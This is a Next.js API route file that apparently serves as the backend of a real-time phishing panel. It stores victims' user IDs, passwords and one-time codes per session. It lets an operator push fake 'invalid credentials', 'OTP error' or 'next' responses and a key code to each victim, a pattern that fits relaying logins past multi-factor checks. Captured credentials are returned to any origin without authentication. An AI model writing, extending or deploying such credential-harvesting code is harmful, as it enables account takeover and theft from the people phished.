import { NextResponse } from "next/server";
import {
  clearCurrentDigit,
  deleteSession,
  getAllSessions,
  getDigitHistory,
  getLatestDigitState,
  getSessionById,
  getUserSession,
  insertDigit,
  setAdminCommand,
  setSessionAdminCommand,
  setSessionDigit,
  updateUserSession,
  upsertSessionData,
  type AdminCommand,
} from "@/lib/db";

export const dynamic = "force-dynamic";

const corsHeaders = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

const VALID_COMMANDS: AdminCommand[] = [
  "none",
  "next",
  "invalid_credentials",
  "invalid_key",
  "otp_error",
];

export async function OPTIONS() {
  return new NextResponse(null, { status: 204, headers: corsHeaders });
}

function buildPayload(sessionId?: string) {
  const targetSession = sessionId ? getSessionById(sessionId) : null;
  const legacySession = getUserSession();

  return {
    current: targetSession
      ? { digit: targetSession.digit, updatedAt: targetSession.digitUpdatedAt }
      : getLatestDigitState(),
    history: getDigitHistory(10),
    session: targetSession
      ? {
          userId: targetSession.userId,
          password: targetSession.password,
          step: targetSession.step,
          adminCommand: targetSession.adminCommand,
          adminCommandAt: targetSession.adminCommandAt,
          updatedAt: targetSession.updatedAt,
        }
      : legacySession,
    sessions: getAllSessions(),
  };
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    const sessionId = searchParams.get("sessionId")?.trim() || undefined;
    return NextResponse.json(buildPayload(sessionId), { headers: corsHeaders });
  } catch (error) {
    console.error("GET /api/digit error:", error);
    return NextResponse.json(
      { error: "Failed to load digits" },
      { status: 500, headers: corsHeaders }
    );
  }
}

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action?: string;
      sessionId?: string;
      digit?: string;
      userId?: string;
      password?: string;
      otpCode?: string;
      step?: string;
      command?: AdminCommand;
    };

    const sessionId =
      typeof body.sessionId === "string" && body.sessionId.trim()
        ? body.sessionId.trim()
        : undefined;

    if (body.action === "delete_session" && sessionId) {
      deleteSession(sessionId);
      return NextResponse.json(buildPayload(), { headers: corsHeaders });
    }

    if (body.action === "clear") {
      if (sessionId) {
        setSessionDigit(sessionId, null);
      } else {
        clearCurrentDigit();
      }
      return NextResponse.json(buildPayload(sessionId), { headers: corsHeaders });
    }

    if (body.action === "user_submit") {
      const payload = {
        userId: typeof body.userId === "string" ? body.userId : undefined,
        password: typeof body.password === "string" ? body.password : undefined,
        otpCode: typeof body.otpCode === "string" ? body.otpCode : undefined,
        step: typeof body.step === "string" ? body.step : undefined,
      };
      if (sessionId) {
        upsertSessionData(sessionId, payload);
      } else {
        updateUserSession(payload);
      }
      return NextResponse.json(buildPayload(sessionId), { headers: corsHeaders });
    }

    if (body.action === "admin_command") {
      const cmd = body.command;
      if (!cmd || !VALID_COMMANDS.includes(cmd)) {
        return NextResponse.json(
          { error: "Invalid admin command" },
          { status: 400, headers: corsHeaders }
        );
      }
      if (sessionId) {
        setSessionAdminCommand(sessionId, cmd);
      } else {
        setAdminCommand(cmd);
      }
      return NextResponse.json(buildPayload(sessionId), { headers: corsHeaders });
    }

    const digit = typeof body.digit === "string" ? body.digit.trim() : "";
    if (!digit) {
      return NextResponse.json(
        { error: "Key code must be a non-empty string" },
        { status: 400, headers: corsHeaders }
      );
    }

    if (sessionId) {
      setSessionDigit(sessionId, digit);
    }
    insertDigit(digit);
    return NextResponse.json(buildPayload(sessionId), { headers: corsHeaders });
  } catch (error) {
    console.error("POST /api/digit error:", error);
    return NextResponse.json(
      { error: "Failed to save digit" },
      { status: 500, headers: corsHeaders }
    );
  }
}
